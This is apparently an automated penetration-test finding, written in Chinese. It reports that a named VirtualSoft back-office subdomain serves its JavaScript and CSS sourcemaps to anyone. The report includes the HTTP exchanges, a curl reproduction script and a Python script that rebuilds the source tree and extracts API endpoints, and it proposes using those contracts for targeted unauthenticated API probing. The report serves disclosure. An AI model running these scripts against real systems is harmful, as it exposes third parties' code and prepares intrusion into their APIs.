# VirtualSoft Backoffice（admincert 子域）/codebase/myapp.js.map 匿名可下载

## 0. 目标面
- 资产：`https://admincert.virtualsoft.tech`（VirtualSoft 白标 SaaS 的认证 / 后台子域，实测 build **v1015**，Webix + webix-jet 管理端，Apache 前置）
- 后端：.NET 网关 `backofficeapi.<brand>.com`；同产品另有 `partnerapi.<brand>.com`、`/api/api/apipv/<lang>/*`
- 静态资源根：`/codebase/`（`myapp.js` + `myapp.js.map` + `myapp.css.map`）
- 凭据需求：**无**。无 Cookie / 无 x-token / 无 Referer / 无签名。
- 执行环境：普通 HTTPS 出口 + 常规浏览器 UA；本机有系统代理时 `--noproxy '*'`。
- Cloudflare 前置：间歇 `error code: 1009`（地区封禁），换出口或重试即可，不是鉴权拒绝。

## 1. 基线：先证明不是兜底页
```http
GET /artx_nonexistent_9f3a_zzz HTTP/2
Host: admincert.virtualsoft.tech
User-Agent: <ARTEX_UA>
```
```http
HTTP/2 404
content-type: text/html; charset=iso-8859-1
content-length: 223

<!DOCTYPE HTML PUBLIC "-//IETF//DTD HTML 2.0//EN">...<h1>Not Found</h1><p>The requested URL /artx_nonexistent_9f3a_zzz was not found on this server.</p>
```

## 2. 主判据：sourcemap 匿名完整可下
```http
GET /codebase/myapp.js.map HTTP/2
Host: admincert.virtualsoft.tech
User-Agent: <ARTEX_UA>
```
```http
HTTP/2 200
content-type: application/javascript
content-length: 14580651

{"version":3,"sources":["webpack:///webpack/bootstrap",
 "webpack:///./sources/config/config.js",
 "webpack:///./node_modules/webix-jet/dist/JetBase.js", ...]
```
`sources` 首项即应用自身 `./sources/config/config.js` —— 说明该构建**没有**裁掉 sourcemap，前端源码树可按 `sources` / `sourcesContent` 原样还原。

## 3. Range 分片复核（不整份落盘）
```http
GET /codebase/myapp.js.map HTTP/2
Host: admincert.virtualsoft.tech
Range: bytes=0-2047
User-Agent: <ARTEX_UA>
```
```http
HTTP/2 206
（2048B，同一 sources 头部）
```

## 4. 同目录 css map：泄露面不止 js
```http
GET /codebase/myapp.css.map HTTP/2
Host: admincert.virtualsoft.tech
User-Agent: <ARTEX_UA>
```
```http
HTTP/2 200
content-type: text/css
content-length: 84144

{"version":3,"sources":["webpack:///./sources/styles/app.css"], ...}
```

## 5. 阴性对照
```http
GET /codebase/myapp.js.map.bak            → 404 / CF 拦
GET /codebase/                            → 不可列举
```
只有真实构建产物名返回 200 —— 不是整目录开放，而是构建产物被静态发布。

## 6. 一步到位的复现脚本
```bash
#!/usr/bin/env bash
# 用法: ./vsoft_map.sh admincert.virtualsoft.tech
set -u
H=${1:?host}
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
C=(curl -sS --noproxy '*' -A "$UA")

echo "[0] baseline (expect 404 223)"
"${C[@]}" -o /dev/null -w '%{http_code} %{size_download}\n' "https://$H/artx_nonexistent_9f3a_zzz"

echo "[1] js sourcemap (expect 200 + 千万字节)"
"${C[@]}" -o map_head.bin -r 0-2047 -w '%{http_code} %{size_download}\n' "https://$H/codebase/myapp.js.map"
head -c 300 map_head.bin; echo

echo "[2] css sourcemap (expect 200 text/css 84144)"
"${C[@]}" -o /dev/null -w '%{http_code} %{content_type} %{size_download}\n' "https://$H/codebase/myapp.css.map"

echo "[3] full pull + parse (uncomment to run)"
# "${C[@]}" -o myapp.js.map "https://$H/codebase/myapp.js.map"
# python3 dump_sources.py myapp.js.map
```

```python
# dump_sources.py —— 还原源码树并抽接口契约
import json, os, re, sys
m = json.load(open(sys.argv[1]))
src, cont = m.get('sources', []), m.get('sourcesContent') or []
print('sources:', len(src), 'sourcesContent:', len(cont))
for i, s in enumerate(src):
    c = cont[i] if i < len(cont) else None
    if not c:
        continue
    p = os.path.join('src_dump', s.split('webpack:///')[-1].replace('..', '_').lstrip('/'))
    os.makedirs(os.path.dirname(p) or '.', exist_ok=True)
    open(p, 'w', encoding='utf-8').write(c)
blob = '\n'.join(x or '' for x in cont)
print('API bases :', sorted(set(re.findall(r'https?://[A-Za-z0-9._\-]+/[A-Za-z0-9._/\-]*', blob)))[:40])
print('API_URL   :', sorted(set(re.findall(r"(?:API_URL|baseUrl|apiUrl)\w*\s*[:=]\s*['\"]([^'\"]+)", blob))))
print('contracts :', sorted(set(re.findall(r"['\"]([A-Z][A-Za-z]+/[A-Z][A-Za-z]+)['\"]", blob))))
```

## 7. 素材落地路径（原始响应，供复核）
`/opt/artex/data/tasks/39/i8405/res2a.tsv`、`/opt/artex/data/tasks/39/i8405/map_head.bin`

## 8. 影响边界
- 已证：`/codebase/myapp.js.map`、`/codebase/myapp.css.map` 匿名可下载，`sources` 含应用自身源码路径。
- 未证：`sourcesContent` 是否内联、是否存在服务端密钥 / 连接串 / token —— 本次按意图只读头部 2KB。
- 因此影响按最小口径记为 low：前端源码与接口契约泄露（模块结构、配置文件名、方法名、参数、API 基址）。
- 契约拿到后可驱动 `backofficeapi.<brand>.com` 与 `/api/api/apipv/` 的定向未鉴权验证（该产品面已多次确认存在匿名可达方法），盲打变有字典。